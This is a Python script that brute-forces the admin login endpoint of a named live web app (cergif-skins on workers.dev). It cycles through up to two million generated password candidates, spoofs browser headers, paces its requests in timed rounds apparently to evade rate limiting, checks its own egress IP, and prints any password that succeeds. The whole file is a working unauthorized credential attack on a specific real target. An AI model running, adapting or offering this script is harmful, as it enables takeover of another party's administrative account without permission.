import urllib.request, urllib.error, time, sys, json, os
from gen_cands import build

TGT = "https://cergif-skins.studentiknn.workers.dev/api/admin/login"
start = int(sys.argv[1]) if len(sys.argv) > 1 else 0
count = int(sys.argv[2]) if len(sys.argv) > 2 else 8
ROUNDS = int(sys.argv[3]) if len(sys.argv) > 3 else 1
WINDOW = int(sys.argv[4]) if len(sys.argv) > 4 else 900

if not os.path.exists('cands.txt'):
    cands = build(2000000)
    with open('cands.txt', 'w', encoding='utf-8') as f:
        f.write('\n'.join(cands))
else:
    cands = [l.rstrip('\n') for l in open('cands.txt', encoding='utf-8') if l.strip()]
print("cands %d start %d count %d rounds %d" % (len(cands), start, count, ROUNDS), flush=True)
try:
    print("egress ip", urllib.request.urlopen("https://api.ipify.org", timeout=15).read().decode().strip(), flush=True)
except Exception as e:
    print("egress ip ERR", e, flush=True)

def hit(pw):
    body = json.dumps({"password": pw}).encode()
    req = urllib.request.Request(TGT, data=body, headers={
        "content-type": "application/json",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "origin": "https://cergif-skins.studentiknn.workers.dev",
        "referer": "https://cergif-skins.studentiknn.workers.dev/admin",
    })
    try:
        r = urllib.request.urlopen(req, timeout=25)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, repr(e)

found = []
for rnd in range(ROUNDS):
    for i in range(count):
        idx = start + rnd * count + i
        pw = cands[idx % len(cands)]
        st, txt = hit(pw)
        print("%d %s %s" % (idx, st, txt[:60]), flush=True)
        if st == 200 and '"ok":true' in txt:
            found.append(pw)
            print("*** FOUND %r %s" % (pw, txt[:300]), flush=True)
    if rnd + 1 < ROUNDS:
        time.sleep(WINDOW)
print("done sent %d found %s" % (count * ROUNDS, found), flush=True)
